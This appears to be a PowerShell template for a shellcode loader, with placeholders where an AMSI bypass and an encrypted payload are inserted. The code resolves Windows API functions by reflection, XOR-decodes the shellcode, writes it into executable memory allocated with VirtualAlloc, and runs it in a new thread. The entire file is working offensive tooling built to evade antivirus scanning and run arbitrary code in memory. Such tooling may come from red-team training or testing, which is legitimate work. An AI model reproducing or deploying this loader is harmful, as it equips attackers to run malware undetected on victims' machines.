
{amsifail}
function LookupFunc {
    Param ($moduleName, $functionName)
    $assem = ([AppDomain]::CurrentDomain.GetAssemblies() | 
    Where-Object { $_.GlobalAssemblyCache -And $_.Location.Split('\\')[-1].
      Equals('System.dll') }).GetType('Microsoft.Win32.UnsafeNativeMethods')
    $tmp=@()
    $assem.GetMethods() | ForEach-Object {If($_.Name -eq "GetProcAddress") {$tmp+=$_}}
    return $tmp[0].Invoke($null, @(($assem.GetMethod('GetModuleHandle')).Invoke($null, @($moduleName)), $functionName))
}
function getDelegateType {
	Param (
		[Parameter(Position = 0, Mandatory = $True)] [Type[]] $func,
		[Parameter(Position = 1)] [Type] $delType = [Void]
	)
	$type = [AppDomain]::CurrentDomain.DefineDynamicAssembly((New-Object System.Reflection.AssemblyName('ReflectedDelegate')), 
    [System.Reflection.Emit.AssemblyBuilderAccess]::Run).
      DefineDynamicModule('InMemoryModule', $false).
      DefineType('MyDelegateType', 'Class, Public, Sealed, AnsiClass, AutoClass', 
      [System.MulticastDelegate])
    $type.DefineConstructor('RTSpecialName, HideBySig, Public', [System.Reflection.CallingConventions]::Standard, $func).SetImplementationFlags('Runtime, Managed')
    $type.DefineMethod('Invoke', 'Public, HideBySig, NewSlot, Virtual', $delType, $func).SetImplementationFlags('Runtime, Managed')
	return $type.CreateType()
}
  
function decodePayload {
  Param (
    [Parameter(Position = 0, Mandatory = $True)] [Byte[]] $encryptedShellcode,
    [Parameter(Position = 1, Mandatory = $True)] [Byte[]] $ivSeed
  )
  for ($i = $encryptedShellcode.Length - 1; $i -ge 0; $i--)
  {
      if ($i -ge $ivSeed.Length)
      {
          $encryptedShellcode[$i] = $encryptedShellcode[$i] -bxor $encryptedShellcode[$i - $ivSeed.Length];
      }
      else
      {
          $encryptedShellcode[$i] = $encryptedShellcode[$i] -bxor $ivSeed[$i];
      }
  }
}

function printBuffer {
    Param (
        [Parameter(Position = 0, Mandatory = $True)] [Byte[]] $buffer
    )
    $output_buffer = ""
    for ($i = 0; $i -lt $buffer.Length; $i++) {
      if ($i -gt 0) {
          $output_buffer += " " + ("{0:X2}" -f $buffer[$i])
      } else {
          $output_buffer += ("{0:X2}" -f $buffer[$i])
      }
    }
    Write-Host $output_buffer
}

{payload}
Write-Host "Size of original buffer: $($buf.length)"

decodePayload $buf $myIvSeed
printBuffer $buf

$lpMem = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((LookupFunc kernel32.dll VirtualAlloc), (getDelegateType @([IntPtr], [UInt32], [UInt32], [UInt32]) ([IntPtr]))).Invoke([IntPtr]::Zero, 0x1000, 0x3000, 0x40)
Write-Host "Allocated memory at: $lpMem"
[System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $lpMem, $buf.length)
Write-Host "Copied shellcode to allocated memory of size $($buf.length)"
$hThread = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((LookupFunc kernel32.dll CreateThread), (getDelegateType @([IntPtr], [UInt32], [IntPtr], [IntPtr], [UInt32], [IntPtr]) ([IntPtr]))).Invoke([IntPtr]::Zero,0,$lpMem,[IntPtr]::Zero,0,[IntPtr]::Zero)
Write-Host "Created thread with handle: $hThread"
[System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((LookupFunc kernel32.dll WaitForSingleObject), (getDelegateType @([IntPtr], [Int32]) ([Int]))).Invoke($hThread, 0xFFFFFFFF)